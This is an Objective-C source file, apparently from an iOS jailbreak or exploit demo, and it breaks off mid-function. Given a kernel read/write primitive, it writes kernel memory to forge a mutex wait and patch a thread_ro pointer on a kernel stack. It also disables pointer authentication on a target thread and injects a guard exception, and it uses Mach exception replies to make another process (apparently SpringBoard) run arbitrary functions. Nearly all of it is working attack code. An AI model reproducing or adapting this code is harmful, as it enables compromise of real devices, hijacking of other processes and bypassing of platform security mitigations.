// Legacy RemoteCall path used by the bundled Demo.

#import <Foundation/Foundation.h>
#import <dlfcn.h>
#import <mach/mach.h>
#import <mach/mach_port.h>
#import <pthread.h>
#import <ptrauth.h>
#import <stdatomic.h>
#import <stdlib.h>
#import <string.h>
#import "demo_target.h"
#import "krw_private.h"

#ifndef MPO_PROVISIONAL_ID_PROT_OPTOUT
#define MPO_PROVISIONAL_ID_PROT_OPTOUT 0x8000
#endif

typedef struct {
    uint64_t __x[29];
    uint64_t __fp;
    uint64_t __lr;
    uint64_t __sp;
    uint64_t __pc;
    uint32_t __cpsr;
    uint32_t __flags;
} rc_thread_state64;

#define RC_EXCEPTION_MSG_SIZE 0x160
#define RC_EXCEPTION_REPLY_SIZE 0x13c

typedef struct {
    mach_msg_header_t Head;
    uint64_t NDR;
    uint32_t exception;
    uint32_t codeCnt;
    uint64_t codeFirst;
    uint64_t codeSecond;
    uint32_t flavor;
    uint32_t old_stateCnt;
    rc_thread_state64 threadState;
    uint64_t padding[2];
} rc_exception_message;

typedef struct {
    mach_msg_header_t Head;
    uint64_t NDR;
    uint32_t RetCode;
    uint32_t flavor;
    uint32_t new_stateCnt;
    rc_thread_state64 threadState;
} __attribute__((packed)) rc_exception_reply;

static mach_port_t rc_create_exception_port(void) {
    mach_port_options_t options = {.flags = MPO_INSERT_SEND_RIGHT | MPO_PROVISIONAL_ID_PROT_OPTOUT, .mpl = {.mpl_qlimit = 0}};
    mach_port_t port = MACH_PORT_NULL;
    kern_return_t kr = mach_port_construct(mach_task_self(), &options, 0, &port);
    if (kr != KERN_SUCCESS) {
        NSLog(@"[rc] mach_port_construct failed kr=%#x (%s)", kr, mach_error_string(kr));
        return MACH_PORT_NULL;
    }
    return port;
}

static void rc_reply_with_state(rc_exception_message* exc, rc_thread_state64* state) {
    uint8_t replyBuf[RC_EXCEPTION_REPLY_SIZE] = {0};
    rc_exception_reply* reply = (rc_exception_reply*)replyBuf;
    reply->Head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0);
    reply->Head.msgh_size = RC_EXCEPTION_REPLY_SIZE;
    reply->Head.msgh_remote_port = exc->Head.msgh_remote_port;
    reply->Head.msgh_local_port = MACH_PORT_NULL;
    reply->Head.msgh_id = exc->Head.msgh_id + 100;
    reply->NDR = exc->NDR;
    reply->RetCode = 0;
    reply->flavor = ARM_THREAD_STATE64;
    reply->new_stateCnt = ARM_THREAD_STATE64_COUNT;
    memcpy(&reply->threadState, state, sizeof(rc_thread_state64));
    kern_return_t kr = mach_msg((mach_msg_header_t*)replyBuf, MACH_SEND_MSG, RC_EXCEPTION_REPLY_SIZE, 0, MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        NSLog(@"[rc] exception reply failed kr=%#x (%s)", kr, mach_error_string(kr));
    }
}

static uint64_t rc_unpac_ptr(uint64_t v) {
    if (!v) return 0;
    // PAC replaces the 39-bit pointer's sign extension. Keep bits 38..0 and
    // restore the kernel address band before any access.
    return (v & 0x7FFFFFFFFFULL) | 0xFFFFFF8000000000ULL;
}

static uint64_t rc_callable_address(uint64_t value) {
#if __has_feature(ptrauth_calls)
    return (uint64_t)(uintptr_t)ptrauth_strip((void*)(uintptr_t)value, ptrauth_key_function_pointer);
#else
    return value;
#endif
}

/* A helper enters thread_set_exception_ports with a dummy thread, then blocks
 * after XNU saves the dummy thread_ro pointer on its 16 KiB kernel stack. KRW
 * replaces that saved pointer with the target thread_ro. XNU then installs
 * our port through its own read-only allocator. A guard AST parks the target
 * on that port, and each reply runs one function before faulting at 0x401.
 * The final reply restores the original target state. */

// These names keep the ported RemoteCall code compact. Every value comes
// from the live layout that RCDemoResolveTarget proved before this path runs.
#define RC_LAYOUT (RCDemoCurrentLayout())
#define RC_TASK_THREADS (RC_LAYOUT->task_threads)
#define RC_TASK_EXC_GUARD (RC_LAYOUT->task_exc_guard)
#define RC_THREAD_CHAIN (RC_LAYOUT->thread_task_threads)
#define RC_THREAD_T_TRO (RC_LAYOUT->thread_t_tro)
#define RC_THREAD_MUTEX_DATA (RC_LAYOUT->thread_mutex_lck_mtx_data)
#define RC_THREAD_CTID (RC_LAYOUT->thread_ctid)
#define RC_TRO_TASK (RC_LAYOUT->thread_ro_task)
#define RC_TRO_EXC_ACTIONS (RC_LAYOUT->thread_ro_exc_actions)
#define RC_THREAD_AST (RC_LAYOUT->thread_ast)
#define RC_THREAD_EXC_OSREASON (RC_LAYOUT->thread_mach_exc_os_reason)
#define RC_THREAD_EXC_CODE (RC_LAYOUT->thread_mach_exc_code)
#define RC_THREAD_EXC_SUBCODE (RC_LAYOUT->thread_mach_exc_subcode)
// Bit 0 makes XNU accept canonical PC/LR values instead of cross-task PAC.
#define RC_THREAD_MACHINE_FLAGS (RC_LAYOUT->thread_machine_flags)
#define RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP 0x1
// XNU denies cross-task state changes while this exception-delivery bit is set.
#define RC_THREAD_OPTIONS (RC_LAYOUT->thread_options)
#define RC_TH_IN_MACH_EXCEPTION 0x8000
#define RC_TH_OPT_IDLE_THREAD 0x80

#define RC_AST_MACH_EXCEPTION 0x1000
#define RC_OS_REASON_GUARD 23
#define RC_GUARD_TYPE_MACH_PORT 0x1
// This reason is above XNU's fatal guard range.
#define RC_GUARD_EXC_NON_FATAL 0x00100000
#define RC_TASK_EXC_GUARD_MP_DELIVER 0x10

#define RC_EXC_GUARD_TYPE 12
#define RC_FAKE_LR 0x401
#define RC_EXC_BEHAVIOR (EXCEPTION_STATE | MACH_EXCEPTION_CODES)
#define RC_INSTALL_MASK (EXC_MASK_GUARD | EXC_MASK_BAD_ACCESS)
#define RC_LOCK_RELEASE 0x40000000  // lck_mtx: NEEDS_WAKEUP, owner 0

// pthread private API used to build suspended threads.
extern int pthread_create_suspended_np(pthread_t* __restrict, const pthread_attr_t* __restrict, void* (*)(void*), void*);
extern mach_port_t pthread_mach_thread_np(pthread_t);

// This shape check is used only after a live object supplies the pointer.
static BOOL rc_kptr_ok(uint64_t v) {
    if (!v || (v >> 48) != 0xffff) return NO;
    uint64_t top = v >> 32;
    return top >= 0xffffffc0 && top <= 0xfffffff0;
}

static BOOL rc_read_safe(uint64_t va, void* out, size_t len) {
    if (len == 0) return YES;
    uint64_t last = 0;
    if (!out || __builtin_add_overflow(va, len - 1, &last) || !rc_kptr_ok(va) || !rc_kptr_ok(last)) return NO;
    return krw_kreadbuf(va, out, len) == KRWStatusOK;
}

static uint64_t rc64_safe(uint64_t va) {
    uint64_t v = 0;
    rc_read_safe(va, &v, 8);
    return v;
}

static uint32_t rc32_safe(uint64_t va) {
    uint32_t v = 0;
    rc_read_safe(va, &v, 4);
    return v;
}

// Preserve the complete machine word and set only XNU's NO_PTRAUTH bit.
static BOOL rc_target_disable_user_jop(uint64_t thread) {
    if (!rc_kptr_ok(thread)) return NO;
    uint64_t q = 0;
    if (!rc_read_safe(thread + RC_THREAD_MACHINE_FLAGS, &q, 8)) return NO;
    if ((uint32_t)q & RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP) return YES;
    uint64_t desired = q | RC_ARM_MACHINE_THREAD_DISABLE_USER_JOP;
    int r = krw_kwrite64_exact(thread + RC_THREAD_MACHINE_FLAGS, desired);
    uint64_t q2 = 0;
    BOOL readOK = rc_read_safe(thread + RC_THREAD_MACHINE_FLAGS, &q2, 8);
    return r == 0 && readOK && q2 == desired;
}

// The parked target cannot accept a cross-task reply while this bit is set.
// Preserve every adjacent scheduler field and clear only the exception bit.
static BOOL rc_target_clear_in_mach_exception(uint64_t thread) {
    if (!rc_kptr_ok(thread)) return NO;
    uint64_t q = 0;
    if (!rc_read_safe(thread + RC_THREAD_OPTIONS, &q, 8)) return NO;
    if (!(q & RC_TH_IN_MACH_EXCEPTION)) return YES;
    uint64_t desired = q & ~(uint64_t)RC_TH_IN_MACH_EXCEPTION;
    int status = krw_kwrite64_exact(thread + RC_THREAD_OPTIONS, desired);
    uint64_t readback = 0;
    BOOL readOK = rc_read_safe(thread + RC_THREAD_OPTIONS, &readback, sizeof(readback));
    return status == KRWStatusOK && readOK && readback == desired;
}

static uint64_t rc_tro_of(uint64_t thread) {
    if (!rc_kptr_ok(thread)) return 0;
    uint64_t tro = rc64_safe(thread + RC_THREAD_T_TRO);
    if (!rc_kptr_ok(tro)) return 0;
    if (rc64_safe(tro) != thread) return 0;
    return tro;
}

// Resolve a thread port name in our own task to its kernel thread struct.
static uint64_t rc_thread_by_port(mach_port_t port) {
    const RCDemoLayout* layout = RC_LAYOUT;
    uint64_t thread = 0;
    if (!layout || !RCDemoResolvePortKobject(layout->self_task, port, &thread, NULL)) return 0;
    return rc_tro_of(thread) ? thread : 0;
}

typedef struct {
    _Atomic int phase;
    _Atomic uint32_t threadPort;
    _Atomic int result;
    pthread_t pthread;
    mach_port_t dummyThread;
    mach_port_t exceptionPort;
} rc_mutex_wake;

enum {
    RC_WAKE_STARTING,
    RC_WAKE_READY,
    RC_WAKE_RUN,
    RC_WAKE_DONE,
    RC_WAKE_CANCEL,
    RC_WAKE_CANCELLED,
};

static void* rc_mutex_wake_thread(void* raw) {
    rc_mutex_wake* wake = raw;
    atomic_store_explicit(&wake->threadPort, mach_thread_self(), memory_order_relaxed);
    atomic_store_explicit(&wake->phase, RC_WAKE_READY, memory_order_release);
    int phase = RC_WAKE_READY;
    while (phase == RC_WAKE_READY) {
        __asm__ volatile("yield");
        phase = atomic_load_explicit(&wake->phase, memory_order_acquire);
    }
    if (phase == RC_WAKE_RUN) {
        kern_return_t result = thread_set_exception_ports(wake->dummyThread, 0, wake->exceptionPort, RC_EXC_BEHAVIOR, ARM_THREAD_STATE64);
        atomic_store_explicit(&wake->result, result, memory_order_relaxed);
        atomic_store_explicit(&wake->phase, RC_WAKE_DONE, memory_order_release);
    } else {
        atomic_store_explicit(&wake->result, KERN_ABORTED, memory_order_relaxed);
        atomic_store_explicit(&wake->phase, RC_WAKE_CANCELLED, memory_order_release);
    }
    return NULL;
}

static void rc_mutex_wake_destroy(rc_mutex_wake* wake) {
    if (!wake) return;
    pthread_join(wake->pthread, NULL);
    mach_port_t port = atomic_load_explicit(&wake->threadPort, memory_order_relaxed);
    if (MACH_PORT_VALID(port)) mach_port_deallocate(mach_task_self(), port);
    free(wake);
}

static rc_mutex_wake* rc_mutex_wake_start(mach_port_t dummyThread, mach_port_t exceptionPort, uint32_t* ownerCtid) {
    rc_mutex_wake* wake = calloc(1, sizeof(*wake));
    if (!wake) return NULL;
    wake->dummyThread = dummyThread;
    wake->exceptionPort = exceptionPort;
    if (pthread_create(&wake->pthread, NULL, rc_mutex_wake_thread, wake)) {
        free(wake);
        return NULL;
    }
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&wake->phase, memory_order_acquire) == RC_WAKE_READY) break;
        usleep(10000);
    }
    mach_port_t port = atomic_load_explicit(&wake->threadPort, memory_order_acquire);
    uint64_t thread = MACH_PORT_VALID(port) ? rc_thread_by_port(port) : 0;
    uint32_t ctid = thread ? rc32_safe(thread + RC_THREAD_CTID) : 0;
    if (!thread || !ctid || ctid >= RC_LOCK_RELEASE) {
        atomic_store_explicit(&wake->phase, RC_WAKE_CANCEL, memory_order_release);
        rc_mutex_wake_destroy(wake);
        return NULL;
    }
    *ownerCtid = ctid;
    return wake;
}

static void rc_mutex_wake_cancel(rc_mutex_wake* wake) {
    if (!wake) return;
    atomic_store_explicit(&wake->phase, RC_WAKE_CANCEL, memory_order_release);
    rc_mutex_wake_destroy(wake);
}

static kern_return_t rc_mutex_wake_issue(rc_mutex_wake* wake) {
    if (!wake || atomic_load_explicit(&wake->phase, memory_order_acquire) != RC_WAKE_READY) return KERN_FAILURE;
    atomic_store_explicit(&wake->phase, RC_WAKE_RUN, memory_order_release);
    for (unsigned tick = 0; tick < 500; ++tick) {
        if (atomic_load_explicit(&wake->phase, memory_order_acquire) == RC_WAKE_DONE) break;
        usleep(10000);
    }
    if (atomic_load_explicit(&wake->phase, memory_order_acquire) != RC_WAKE_DONE) return KERN_OPERATION_TIMED_OUT;
    kern_return_t result = atomic_load_explicit(&wake->result, memory_order_relaxed);
    rc_mutex_wake_destroy(wake);
    return result;
}

static int rc_task_threads2(uint64_t task, uint64_t* out, int max) {
    uint64_t head = task + RC_TASK_THREADS;
    uint64_t cur = rc64_safe(head);
    int count = 0;
    for (int i = 0; i < max + 16 && cur && cur != head; i++) {
        if (!rc_kptr_ok(cur)) break;
        uint64_t tro = rc_tro_of(cur);
        if (tro && rc64_safe(tro + RC_TRO_TASK) == task) {
            if (count < max) out[count++] = cur;
        }
        uint64_t next = rc64_safe(cur + RC_THREAD_CHAIN);
        if (next == cur) break;
        cur = next;
    }
    return count;
}

// The signed stack pointer appears after the helper's first context switch.
static uint64_t rc_stack_saved_state(uint64_t thread) {
    if (!rc_kptr_ok(thread)) return 0;
    uint64_t rawv = 0;
    for (int attempt = 0; attempt < 80; attempt++) {
        rawv = rc64_safe(thread + RC_LAYOUT->thread_machine_kstackptr);
        if (rawv) break;
        usleep(25000);
    }
    uint64_t unp = rc_unpac_ptr(rawv);
    if (!unp || (unp & 7)) return 0;
    uint64_t top = unp >> 32;
    if (top < 0xffffff80 || top > 0xfffffff0) return 0;
    return unp;
}

// Compare stack words only with the dummy's validated thread_ro pointer.
static BOOL rc_same_kernel_pointer(uint64_t candidate, uint64_t trusted) {
    return candidate && trusted && rc_unpac_ptr(candidate) == rc_unpac_ptr(trusted);
}

static BOOL rc_matches_dummy_tro(uint64_t candidate, uint64_t initialTro, uint64_t currentTro) {
    return rc_same_kernel_pointer(candidate, initialTro) || rc_same_kernel_pointer(candidate, currentTro);
}

static uint64_t rc_find_spilled_tro(uint64_t kstack, uint64_t initialTro, uint64_t currentTro, uint64_t* savedTro) {
    uint64_t sp = rc_unpac_ptr(rc64_safe(kstack + RC_LAYOUT->arm_kernel_saved_state_sp));
    uint64_t wantedLR = RC_LAYOUT->tro_lock_return;
    int32_t spillFromFP = RC_LAYOUT->tro_spill_from_fp;
    const uint64_t stackSize = 0x4000;
    uint64_t stackBase = kstack & ~(stackSize - 1);
    uint64_t stackEnd = stackBase + stackSize;
    if (!rc_kptr_ok(sp) || !rc_kptr_ok(stackEnd - 1) || sp < stackBase || sp >= kstack || kstack >= stackEnd || (sp & 7) || (kstack & 7)) {
        return 0;
    }
    size_t size = (size_t)(stackEnd - sp);
    if (size < 0x80 || size > stackSize) return 0;

    // Search the assigned 16 KiB stack. The scheduler can omit frame links, so
    // the exact post-lock return address selects X27's spill relative to FP.
    uint8_t* bytes = malloc(size);
    if (!bytes || krw_kreadbuf(sp, bytes, size) != KRWStatusOK) {
        free(bytes);
        return 0;
    }
    uint64_t returnSlot = 0;
    uint64_t pointerSlot = 0;
    uint64_t returnValue = 0;
    uint64_t pointerValue = 0;
    unsigned returnMatches = 0;
    unsigned pointerMatches = 0;
    for (size_t offset = 0; offset + 8 <= size; offset += 8) {
        uint64_t value = 0;
        memcpy(&value, bytes + offset, sizeof(value));
        if (rc_matches_dummy_tro(value, initialTro, currentTro)) {
            pointerSlot = sp + offset;
            pointerValue = value;
            ++pointerMatches;
        }
        if (offset < 8 || rc_unpac_ptr(value) != wantedLR) continue;
        uint64_t fp = sp + offset - 8;
        uint64_t slot = (uint64_t)((int64_t)fp + spillFromFP);
        if (slot < sp || slot + 8 > stackEnd || (slot & 7)) continue;
        uint64_t spilled = 0;
        memcpy(&spilled, bytes + (size_t)(slot - sp), sizeof(spilled));
        if (!rc_kptr_ok(rc_unpac_ptr(spilled))) continue;
        returnSlot = slot;
        returnValue = spilled;
        ++returnMatches;
    }
    free(bytes);
    if (returnMatches == 1) {
        *savedTro = returnValue;
        return returnSlot;
    }
    if (returnMatches == 0 && pointerMatches == 1) {
        *savedTro = pointerValue;
        return pointerSlot;
    }
    return 0;
}

// Keep power accounting from joining the dummy's forged mutex wait.
static BOOL rc_hide_dummy_from_accounting(uint64_t thread) {
    uint64_t address = thread + RC_THREAD_OPTIONS;
    for (unsigned attempt = 0; attempt < 4; ++attempt) {
        uint64_t options = rc64_safe(address);
        if (options & RC_TH_OPT_IDLE_THREAD) return YES;
        int status = krw_kwrite64_exact(address, options | RC_TH_OPT_IDLE_THREAD);
        uint64_t readback = rc64_safe(address);
        if (status == KRWStatusOK && (readback & RC_TH_OPT_IDLE_THREAD)) return YES;
    }
    return NO;
}

static BOOL rc_patch_slot(uint64_t slot, uint64_t dummyTro, uint64_t targetTro) {
    int r = krw_kwrite64_exact(slot, targetTro);
    if (r != 0 || rc64_safe(slot) != targetTro) {
        // Put the needle back so a released thread never resumes with a bad
        // thread_ro pointer.
        krw_kwrite64_exact(slot, dummyTro);
        return NO;
    }
    return YES;
}

// Defined in the session section.
static BOOL rc_wait_exception(mach_port_t port, rc_exception_message* exc, int timeoutMs);
static void rc_reply(rc_exception_message* exc, rc_thread_state64* state);

// A retained waiter makes further installs and process exit unsafe.
static int g_rcSessionUnsafe = 0;

BOOL rc_session_unsafe(void) {
    return g_rcSessionUnsafe != 0;
}

// Run the trojan install.  Returns YES when the target tro's actions were
// verified to point at exPort.
static BOOL rc_install_actions(uint64_t targetThread, uint64_t targetTro, mach_port_t exPort) {
    if (g_rcSessionUnsafe) return NO;
    void* dummyFn = dlsym(RTLD_DEFAULT, "getpid");
    void* callFn = dlsym(RTLD_DEFAULT, "thread_set_exception_ports");
    void* exitFn = dlsym(RTLD_DEFAULT, "pthread_exit");
    if (!dummyFn || !callFn || !exitFn) return NO;

    // --- resolve the dummy thread (its tro is the needle) ------------------
    pthread_t dummyPt = NULL;
    if (pthread_create_suspended_np(&dummyPt, NULL, (void* (*)(void*))dummyFn, NULL) != 0) return NO;
    mach_port_t dummyPort = pthread_mach_thread_np(dummyPt);
    uint64_t dummyThread = rc_thread_by_port(dummyPort);
    if (!dummyThread) return NO;
    uint64_t dummyTro = rc64_safe(dummyThread + RC_THREAD_T_TRO);
    uint64_t mutexQword = rc64_safe(dummyThread + RC_THREAD_MUTEX_DATA);
    uint32_t mutexData = (uint32_t)mutexQword;
    uint32_t mutexTail = (uint32_t)(mutexQword >> 32);
    if (!dummyTro || mutexData != 0 || mutexTail != 0) return NO;
    if (!rc_hide_dummy_from_accounting(dummyThread)) return NO;

    usleep(250000);

    // --- create the syscall thread; its stack is read after it blocks ------
    pthread_t callPt = NULL;
    if (pthread_create_suspended_np(&callPt, NULL, (void* (*)(void*))callFn, NULL) != 0) return NO;
    mach_port_t callPort = pthread_mach_thread_np(callPt);
    uint64_t callThread = rc_thread_by_port(callPort);
    if (!callThread) {
        pthread_cancel(callPt);
        return NO;
    }
    arm_thread_state64_t callState = {0};
    mach_msg_type_number_t callStateCount = ARM_THREAD_STATE64_COUNT;
    kern_return_t stateKr = thread_get_state(callPort, ARM_THREAD_STATE64, (thread_state_t)&callState, &callStateCount);
    if (stateKr != KERN_SUCCESS) {
        pthread_cancel(callPt);
        return NO;
    }
    // Apple's helpers sign PC and LR for this suspended thread.
    arm_thread_state64_set_pc_fptr(callState, callFn);
    arm_thread_state64_set_lr_fptr(callState, exitFn);
    callState.__x[0] = dummyPort;
    callState.__x[1] = RC_INSTALL_MASK;
    callState.__x[2] = exPort;
    callState.__x[3] = RC_EXC_BEHAVIOR;
    callState.__x[4] = ARM_THREAD_STATE64;
    stateKr = thread_set_state(callPort, ARM_THREAD_STATE64, (thread_state_t)&callState, ARM_THREAD_STATE64_COUNT);
    if (stateKr != KERN_SUCCESS) {
        pthread_cancel(callPt);
        return NO;
    }
    usleep(250000);

    // The recorded owner must also perform the real lock/unlock wake.
    uint32_t ownerCtid = 0;
    rc_mutex_wake* wake = rc_mutex_wake_start(dummyPort, exPort, &ownerCtid);
    if (!wake) {
        pthread_cancel(callPt);
        return NO;
    }

    // --- arm the block: dummy mutex looks owned by our live thread ---------
    int mr = krw_kwrite64_exact(dummyThread + RC_THREAD_MUTEX_DATA, (uint64_t)ownerCtid);
    uint32_t mutexNow = rc32_safe(dummyThread + RC_THREAD_MUTEX_DATA);
    if (mr != 0 || mutexNow != ownerCtid) {
        rc_mutex_wake_cancel(wake);
        pthread_cancel(callPt);
        return NO;
    }

    // The helper already has a signed entry state. Resume it once so it enters
    // thread_set_exception_ports and parks on the forged dummy mutex.
    kern_return_t resKr = thread_resume(callPort);
    if (resKr != KERN_SUCCESS) {
        uint64_t clear = 0;
        krw_kwritebuf(dummyThread + RC_THREAD_MUTEX_DATA, &clear, 8);
        rc_mutex_wake_cancel(wake);
        pthread_cancel(callPt);
        return NO;
    }
    usleep(550000);

    // XNU keeps the dummy thread_ro in X27 across the mutex wait. Patch its
    // spill only after the helper parks, or the running helper can overwrite it.
    uint64_t slot = 0;
    uint64_t savedTro = 0;
    BOOL needle = NO;
    for (int i = 0; i < 3 && !needle; i++) {
        if (i) usleep(200000);
        uint64_t ks = rc_stack_saved_state(callThread);
        if (!ks) continue;
        uint64_t currentDummyTro = rc_tro_of(dummyThread);
        if (!currentDummyTro) continue;
        if (!slot) {
            slot = rc_find_spilled_tro(ks, dummyTro, currentDummyTro, &savedTro);
        }
        uint64_t reg = rc64_safe(ks + 0x40);
        uint64_t spilled = slot ? rc64_safe(slot) : 0;
        if (slot && spilled == savedTro && rc_kptr_ok(rc_unpac_ptr(spilled))) {
            needle = YES;
        } else if (rc_matches_dummy_tro(reg, dummyTro, currentDummyTro)) {
            slot = ks + 0x40;
            savedTro = reg;
            needle = YES;
        }
    }
    BOOL patched = NO;
    if (needle) patched = rc_patch_slot(slot, savedTro, targetTro);

    // --- release + kick + verify -------------------------------------------
    // Require the dedicated owner, NEEDS_WAKEUP, and zero waiter tails before
    // publishing the ownerless handoff.
    uint64_t parkedQword = 0;
    BOOL parked = NO;
    for (unsigned attempt = 0; attempt < 3; ++attempt) {
        parkedQword = rc64_safe(dummyThread + RC_THREAD_MUTEX_DATA);
        uint32_t state = (uint32_t)parkedQword;
        uint32_t owner = state & 0x0fffffff;
        uint32_t flags = state & 0xf0000000;
        uint32_t tails = (uint32_t)(parkedQword >> 32);
        parked = owner == ownerCtid && flags == RC_LOCK_RELEASE && tails == 0;
        if (parked) break;
        usleep(20000);
    }
    if (!parked) {
        g_rcSessionUnsafe = 1;
        return NO;
    }

    // Replace the full 8-byte mutex word. Keeping the old waiter tail in its
    // upper 4 bytes makes the dedicated owner block instead of waking it.
    uint64_t relQword = RC_LOCK_RELEASE;
    uint64_t relNow = 0;
    for (int attempt = 0; attempt < 4; attempt++) {
        krw_kwritebuf(dummyThread + RC_THREAD_MUTEX_DATA, &relQword, 8);
        relNow = rc64_safe(dummyThread + RC_THREAD_MUTEX_DATA);
        if ((relNow & 0xffffffffULL) == RC_LOCK_RELEASE) break;
        usleep(100000);
    }
    kern_return_t kick = KERN_FAILURE;
    if ((relNow & 0xffffffffULL) == RC_LOCK_RELEASE) {
        kick = rc_mutex_wake_issue(wake);
    } else {
        g_rcSessionUnsafe = 1;
    }
    if (kick != KERN_SUCCESS) g_rcSessionUnsafe = 1;

    BOOL installed = NO;
    {
        // XNU publishes the installed action array at thread_ro+0x30.
        usleep(700000);
        uint64_t actionsPtr = rc64_safe(targetTro + RC_TRO_EXC_ACTIONS);
        installed = patched && kick == KERN_SUCCESS && rc_kptr_ok(actionsPtr);
    }
    if (g_rcSessionUnsafe) return NO;
    return installed;
}

// --- guard injection -------------------------------------------------------

// Accept cpu_data only when it points back to this active thread.
static BOOL rc_find_cpu_ast(uint64_t thread, uint64_t* cpuData, uint32_t* activeThread, uint32_t* pendingAST) {
    for (unsigned attempt = 0; attempt < 20; ++attempt) {
        for (uint32_t threadOffset = 0x180; threadOffset <= 0x220; threadOffset += 8) {
            uint64_t cpu = rc64_safe(thread + threadOffset);
            if (!rc_kptr_ok(cpu)) continue;
            for (uint32_t active = 0x20; active <= 0x50; active += 8) {
                if (rc64_safe(cpu + active) != thread) continue;
                *cpuData = cpu;
                *activeThread = active;
                *pendingAST = active + 0x1c;
                return YES;
            }
        }
        usleep(5000);
    }
    return NO;
}

static BOOL rc_inject_guard(uint64_t thread, uint64_t task) {
    uint64_t q = rc64_safe(task + RC_TASK_EXC_GUARD - 4);
    uint32_t guard = (uint32_t)(q >> 32);
    if (!(guard & RC_TASK_EXC_GUARD_MP_DELIVER)) {
        // Preserve the neighboring 32-bit field and set only MP_DELIVER.
        uint64_t nq = q | ((uint64_t)RC_TASK_EXC_GUARD_MP_DELIVER << 32);
        int r = krw_kwrite64_exact(task + RC_TASK_EXC_GUARD - 4, nq);
        uint32_t now = rc32_safe(task + RC_TASK_EXC_GUARD);
        if (r != 0 || !(now & RC_TASK_EXC_GUARD_MP_DELIVER)) return NO;
    }

    uint64_t code = ((uint64_t)RC_GUARD_TYPE_MACH_PORT << 61) | ((uint64_t)RC_GUARD_EXC_NON_FATAL << 32) | 0x4141;
    // Publish the guard fields before arming the AST.
    int wc = krw_kwritebuf(thread + RC_THREAD_EXC_CODE, &code, 8);
    int ws = krw_kwritebuf(thread + RC_THREAD_EXC_SUBCODE, &(uint64_t){0}, 8);
    // Write os_reason and exception_type as one complete socket word.
    uint64_t osType = ((uint64_t)RC_EXC_GUARD_TYPE << 32) | (uint64_t)RC_OS_REASON_GUARD;
    int wo = krw_kwrite64_exact(thread + RC_THREAD_EXC_OSREASON, osType);
    if (wc || ws || wo) return NO;
    // Arm the thread and live CPU without readback because the target can
    // consume either AST bit immediately.
    uint64_t astQ = rc64_safe(thread + RC_THREAD_AST - 4);
    uint64_t astNq = astQ | ((uint64_t)RC_AST_MACH_EXCEPTION << 32);
    int r = krw_kwrite64_exact_noreadback(thread + RC_THREAD_AST - 4, astNq);
    uint64_t cpuData = 0;
    uint32_t activeThread = 0, pendingAST = 0;
    if (rc_find_cpu_ast(thread, &cpuData, &activeThread, &pendingAST)) {
        uint64_t pending = rc64_safe(cpuData + pendingAST - 4);
        krw_kwrite64_exact_noreadback(cpuData + pendingAST - 4, pending | ((uint64_t)RC_AST_MACH_EXCEPTION << 32));
    }
    return r == 0;
}

// --- exception session -----------------------------------------------------

typedef struct {
    mach_port_t exPort;
    uint64_t thread;
    uint64_t tro;
    uint64_t task;
    rc_thread_state64 original;  // state to restore
    BOOL haveOriginal;
    // The next call consumes this held fault and leaves its return fault here.
    rc_exception_message pending;
    BOOL havePending;
} rc_session;

static BOOL rc_wait_exception(mach_port_t port, rc_exception_message* exc, int timeoutMs) {
    memset(exc, 0, sizeof(*exc));
    kern_return_t kr = mach_msg(&exc->Head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0, RC_EXCEPTION_MSG_SIZE, port, timeoutMs, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        NSLog(@"[rc] wait exception kr=%#x (%s)", kr, mach_error_string(kr));
        return NO;
    }
    return YES;
}

static void rc_reply(rc_exception_message* exc, rc_thread_state64* state) {
    rc_thread_state64 st = *state;
    st.__flags = 0;
    rc_reply_with_state(exc, &st);
}

// Install actions, inject the guard, and hold the target's exception.
static BOOL rc_session_start(rc_session* s, uint64_t thread, uint64_t tro, uint64_t task) {
    memset(s, 0, sizeof(*s));
    s->thread = thread;
    s->tro = tro;
    s->task = task;
    // Set NO_PTRAUTH before arming an exception that the app must answer.
    if (!rc_target_disable_user_jop(thread)) return NO;
    s->exPort = rc_create_exception_port();
    if (!s->exPort) return NO;
    if (!rc_install_actions(thread, tro, s->exPort)) return NO;

    if (!task) return NO;
    if (!rc_inject_guard(thread, task)) return NO;

    rc_exception_message exc;
    // The AST fires on the thread's next return to userspace.
    if (!rc_wait_exception(s->exPort, &exc, 10000)) return NO;
    if (exc.exception != RC_EXC_GUARD_TYPE) {
        NSLog(@"[rc] session: unexpected exception %u", exc.exception);
        rc_reply(&exc, &exc.threadState);
        return NO;
    }
    s->original = exc.threadState;
    s->haveOriginal = YES;
    // Hold this guard until the first call answers it.
    s->pending = exc;
    s->havePending = YES;
    return YES;
}

// One remote call.  Consumes the parked fault, runs fn with up to 8 args,
// captures the return value and re-parks the thread.
static uint64_t rc_session_call(rc_session* s, uint64_t fn, const uint64_t* args, int nargs, int timeoutMs) {
    if (!s->havePending) {
        if (!rc_wait_exception(s->exPort, &s->pending, timeoutMs)) return 0;
        s->havePending = YES;
    }
    rc_exception_message exc = s->pending;
    s->havePending = NO;
    rc_thread_state64 st = exc.threadState;
    for (int i = 0; i < nargs && i < 8; i++) st.__x[i] = args[i];
    uint64_t pc = rc_callable_address(fn);
    st.__pc = pc;
    st.__lr = RC_FAKE_LR;
    if (!rc_target_clear_in_mach_exception(s->thread)) {
        NSLog(@"[rc] call: cannot clear TH_IN_MACH_EXCEPTION; aborting call");
        return 0;
    }
    rc_reply(&exc, &st);

    rc_exception_message exc2;
    if (!rc_wait_exception(s->exPort, &exc2, timeoutMs)) return 0;
    s->pending = exc2;
    s->havePending = YES;
    return exc2.threadState.__x[0];
}

// Restore the thread's original state (consumes the pending parked fault).
// The state is passed back verbatim, flags included: the delivered flags
// carry the kernel-signing/user-diversifier bits that make the real PC/LR
// (in particular a possible IB-signed LR) round-trip correctly.
static void rc_session_stop(rc_session* s, int timeoutMs) {
    if (!s->havePending) {
        if (!rc_wait_exception(s->exPort, &s->pending, timeoutMs)) return;
        s->havePending = YES;
    }
    if (!rc_target_clear_in_mach_exception(s->thread)) {
        NSLog(@"[rc] session: cannot clear TH_IN_MACH_EXCEPTION; not restoring");
        return;
    }
    rc_reply_with_state(&s->pending, &s->original);
    s->havePending = NO;
}

// --- remote memory + SpringBoard UI demo -----------------------------------

static uint64_t g_rcMsgSend;

static uint64_t rc_nsclass(const char* name) {
    extern Class objc_getClass(const char*);
    static int loaded;
